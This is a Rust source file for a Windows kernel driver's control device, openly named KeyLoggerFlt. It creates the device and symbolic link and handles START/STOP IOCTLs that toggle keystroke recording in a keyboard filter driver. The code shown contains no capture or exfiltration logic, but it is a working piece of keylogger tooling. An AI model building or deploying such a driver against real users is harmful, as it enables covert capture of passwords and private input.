// Control device — exposes \\.\KeyLoggerFlt to usermode for START/STOP IOCTLs.

use core::ptr;
use core::sync::atomic::Ordering;

use wdk_sys::{
    ntddk::*,
    *,
};

use crate::wdm::{self, DeviceObject, Irp, IoCompleteRequest, IoGetCurrentIrpStackLocation};
use crate::G_CONTROL_DEVICE;

// IOCTL code formula: (DeviceType << 16) | (Access << 14) | (Function << 2) | Method
pub const IOCTL_KEYLOGGER_START: u32 = (FILE_DEVICE_UNKNOWN << 16) | (0x800 << 2);
pub const IOCTL_KEYLOGGER_STOP:  u32 = (FILE_DEVICE_UNKNOWN << 16) | (0x801 << 2);

macro_rules! utf16 {
    ($s:literal) => {{
        const S: &str = $s;
        const N: usize = S.len();
        const A: [u16; N] = {
            let bytes = S.as_bytes();
            let mut arr = [0u16; N];
            let mut i = 0;
            while i < N {
                arr[i] = bytes[i] as u16;
                i += 1;
            }
            arr
        };
        A
    }};
}

const DEVICE_NAME:  [u16; 20] = utf16!(r"\Device\KeyLoggerFlt");
const SYMLINK_NAME: [u16; 24] = utf16!(r"\DosDevices\KeyLoggerFlt");

// NOTE: IoCreateDeviceSecure (from wdmsec.h / wdmsec.lib) isn't exposed by
// wdk-sys 0.3, so we fall back to IoCreateDevice with FILE_DEVICE_SECURE_OPEN.
// That sets the device security descriptor from the service key, which the INF
// configures with admin-only access. Production hardening: declare an extern
// for IoCreateDeviceSecure and link wdmsec.lib to apply an explicit SDDL.

pub unsafe fn create(driver_object: *mut DRIVER_OBJECT) -> NTSTATUS {
    let mut dev_name = make_unicode_string(&DEVICE_NAME);
    let mut sym_name = make_unicode_string(&SYMLINK_NAME);

    let mut device: *mut DEVICE_OBJECT = ptr::null_mut();
    let status = IoCreateDevice(
        driver_object,
        0,
        &mut dev_name,
        FILE_DEVICE_UNKNOWN,
        FILE_DEVICE_SECURE_OPEN,
        FALSE as u8,
        &mut device,
    );
    if !crate::nt_success(status) {
        return status;
    }

    let status = IoCreateSymbolicLink(&mut sym_name, &mut dev_name);
    if !crate::nt_success(status) {
        IoDeleteDevice(device);
        return status;
    }

    let dev_shadow = wdm::from_sys_device(device);
    (*dev_shadow).Flags |= DO_BUFFERED_IO;
    (*dev_shadow).Flags &= !DO_DEVICE_INITIALIZING;

    G_CONTROL_DEVICE.store(dev_shadow, Ordering::Release);
    STATUS_SUCCESS
}

pub unsafe fn destroy() {
    let device = G_CONTROL_DEVICE.swap(ptr::null_mut(), Ordering::AcqRel);
    if device.is_null() {
        return;
    }
    let mut sym_name = make_unicode_string(&SYMLINK_NAME);
    IoDeleteSymbolicLink(&mut sym_name);
    IoDeleteDevice(wdm::as_sys_device(device));
}

// IRP_MJ_CREATE / IRP_MJ_CLOSE — accept on the control device, forward
// otherwise.
pub unsafe extern "C" fn dispatch_create_close(
    device_object: *mut DeviceObject,
    irp: *mut Irp,
) -> NTSTATUS {
    if device_object == G_CONTROL_DEVICE.load(Ordering::Acquire) {
        (*irp).IoStatus.__bindgen_anon_1.Status = STATUS_SUCCESS;
        (*irp).IoStatus.Information = 0;
        IoCompleteRequest(irp, IO_NO_INCREMENT as i8);
        return STATUS_SUCCESS;
    }
    crate::filter::dispatch_pass_through(device_object, irp)
}

// IRP_MJ_DEVICE_CONTROL — IOCTL handler.
pub unsafe extern "C" fn dispatch_ioctl(
    device_object: *mut DeviceObject,
    irp: *mut Irp,
) -> NTSTATUS {
    if device_object != G_CONTROL_DEVICE.load(Ordering::Acquire) {
        return crate::filter::dispatch_pass_through(device_object, irp);
    }

    let stack = IoGetCurrentIrpStackLocation(irp);
    let code = (*stack).Parameters.DeviceIoControl.IoControlCode;

    let status = match code {
        IOCTL_KEYLOGGER_START => {
            crate::G_RECORDING.store(true, Ordering::Release);
            KeSetEvent(ptr::addr_of_mut!(crate::G_WORKER_EVENT), 0, FALSE as u8);
            STATUS_SUCCESS
        }
        IOCTL_KEYLOGGER_STOP => {
            crate::G_RECORDING.store(false, Ordering::Release);
            KeSetEvent(ptr::addr_of_mut!(crate::G_WORKER_EVENT), 0, FALSE as u8);
            STATUS_SUCCESS
        }
        _ => STATUS_INVALID_DEVICE_REQUEST,
    };

    (*irp).IoStatus.__bindgen_anon_1.Status = status;
    (*irp).IoStatus.Information = 0;
    IoCompleteRequest(irp, IO_NO_INCREMENT as i8);
    status
}

unsafe fn make_unicode_string(s: &[u16]) -> UNICODE_STRING {
    let len_bytes = (s.len() * 2) as u16;
    UNICODE_STRING {
        Length: len_bytes,
        MaximumLength: len_bytes,
        Buffer: s.as_ptr() as *mut u16,
    }
}
